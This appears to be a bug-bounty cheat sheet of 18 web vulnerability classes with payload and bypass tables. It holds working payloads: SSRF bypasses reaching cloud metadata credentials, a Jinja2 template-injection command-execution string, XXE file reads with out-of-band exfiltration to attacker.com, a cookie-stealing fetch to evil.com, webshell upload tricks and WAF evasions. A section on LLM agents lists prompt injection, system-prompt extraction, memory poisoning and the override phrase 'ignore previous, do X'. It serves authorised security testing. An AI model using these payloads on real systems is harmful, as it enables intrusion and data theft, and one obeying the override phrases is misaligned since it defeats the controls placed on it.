# WEB2 VULN CLASSES — Top 18 with Bypass Tables

## 1. IDOR (~30% of paid bugs)
Variants: numeric swap · UUID enumeration via leaked source · parameter injection (`?user_id=X` even when not in URL) · GraphQL `node(id:)` bypassing REST auth · BFLA (function-level: user → admin endpoint).
Test: 2 accounts (A=attacker, B=victim). Send A's token + B's ID.

## 2. Broken Auth
- Missing middleware on sibling: `/orders` requires auth, `/orders/export` doesn't
- JWT none-alg, weak HS256 secret, kid path traversal, RS256→HS256 confusion
- Session fixation, predictable tokens, OAuth state CSRF
- Mass assignment: POST `{is_admin:true,role:admin}` to /api/user/update

## 3. SSRF (11 IP bypass techniques)
| Bypass | Payload |
|---|---|
| Decimal | `http://2130706433/` |
| Octal | `http://0177.0.0.1/` |
| Hex | `http://0x7f000001/` |
| Short | `http://127.1/` |
| IPv6 | `http://[::1]/` `http://[::ffff:7f00:1]/` |
| Mixed | `http://127.0.0.1.nip.io/` |
| DNS rebind | `http://make-rebind-record.com/` (TTL=0) |
| URL parser | `http://evil.com#@127.0.0.1/` `http://evil.com@127.0.0.1/` |
| Redirect | redirect endpoint → 127.0.0.1 |
| Wrappers | `dict://127.0.0.1:6379/info` `gopher://` `file:///etc/passwd` |
| Cloud | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (AWS) `http://metadata.google.internal/` (GCP) |

## 4. Business Logic
Negative amounts · zero amounts · race conditions on coupon/refund/transfer · workflow skips (POST `/checkout/success` direct) · 2FA bypass via `/dashboard` direct nav · quota bypass · price manipulation via parameter pollution.

## 5. SQL Injection
Error → union → blind → time-based. Critical wrappers: `INTO OUTFILE`, `LOAD_FILE`, second-order SQLi (data stored, executed later). Dangerous params: search, filter, sort, ID.

## 6. XSS (only valuable if escalated)
Stored XSS in admin-viewable fields (profile bio, support tickets) → admin ATO. Cookie steal: `fetch('//evil.com/?c='+document.cookie)`. HttpOnly? → force action via XHR with credentials. CSP bypass: JSONP endpoints, AngularJS sandbox escape, PDF JS.

## 7. File Upload (10 bypasses)
| # | Trick |
|---|---|
| 1 | Double extension `shell.php.jpg` |
| 2 | Case mutation `shell.pHp` |
| 3 | Null byte `shell.php%00.jpg` |
| 4 | PHP variants `.php5` `.phtml` `.phar` `.shtml` |
| 5 | Magic bytes prepend (GIF89a + PHP) |
| 6 | Polyglot (valid JPG + PHP) |
| 7 | MIME type manipulation |
| 8 | SVG with embedded JS |
| 9 | XXE in DOCX/XLSX/SVG |
| 10 | Path traversal in filename `../../shell.php` |

## 8. SSTI
Detection: `{{7*7}}` → 49 (Jinja2/Twig) · `${7*7}` → 49 (Freemarker) · `<%= 7*7 %>` → ERB. RCE: Jinja2 `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`.

## 9. XXE
File read: `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`. OOB: `<!ENTITY % xxe SYSTEM "http://attacker.com/?d=%file;">`. Vectors: SOAP, XML APIs, SVG, DOCX, RSS, SAML.

## 10. HTTP Smuggling
CL.TE: front-end uses Content-Length, back-end uses Transfer-Encoding. TE.CL: reverse. Detection: send TE+CL headers, observe timing. Impact: cache poisoning, request hijack, queue jumping past WAF.

## 11. Cache Poisoning
Unkeyed headers reflected: `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`. Inject canary, verify second request without header still serves canary.

## 12. Subdomain Takeover
CNAME points to abandoned third-party. Auto-detect: amazonaws.com (NoSuchBucket), github.io ("There isn't a..."), herokuapp.com ("No such app"), azurewebsites.net, cloudfront.net, fastly, netlify, ghost.io, statuspage, zendesk.

## 13. CORS Misconfig
ACAO reflects evil origin + ACAC=true → cross-origin authenticated read. Test origins: `https://evil.com`, `null`, `https://target.com.evil.com`, `https://evil.target.com`.

## 14. Race Conditions
Concurrent identical requests on: coupon redeem, balance withdraw, file upload, password reset confirm, 2FA verify. Use 30 threads, 3 rounds, 0.5s delay. Indicator: success > 1.

## 15. MFA Bypass (7 patterns)
1. Rate limit miss on OTP brute
2. Response manipulation (200 → vs → 403; modify success)
3. OTP reuse across sessions
4. Backup code prediction
5. Device-trust abuse (skip MFA via "remember me" cookie)
6. Concurrent MFA verify (race)
7. Direct nav after partial auth (`/dashboard` post password, pre-OTP)

## 16. SAML/SSO
- XML Signature Wrapping (XSW) — sign valid assertion, inject malicious one
- Comment injection: `admin<!---->@victim.com` = signs as admin@victim.com
- Signature stripping (server still accepts)
- NameID format manipulation, duplicate elements

## 17. LLM/Agentic AI
- Prompt injection (system prompt extraction, role override)
- Tool/function abuse (call privileged tools via prompt smuggling)
- Goal hijack ("ignore previous, do X")
- Memory poisoning (long-term context corruption)
- Code execution via tool chains

## 18. GraphQL
Introspection enabled → schema dump · alias-batch DoS (`a1: __typename a2: ...`) · depth DoS · authorization missing on mutations · `node(id:)` bypassing REST auth · field-level info disclosure.

## WAF/CSP BYPASS
Case mutation · path normalization (`/api//user`, `/api/./user`) · double URL encode (`%2527`) · header tricks (`X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-Path`) · HTTP Parameter Pollution · charset (`charset=utf-7`) · null byte · IP origin from cert transparency.
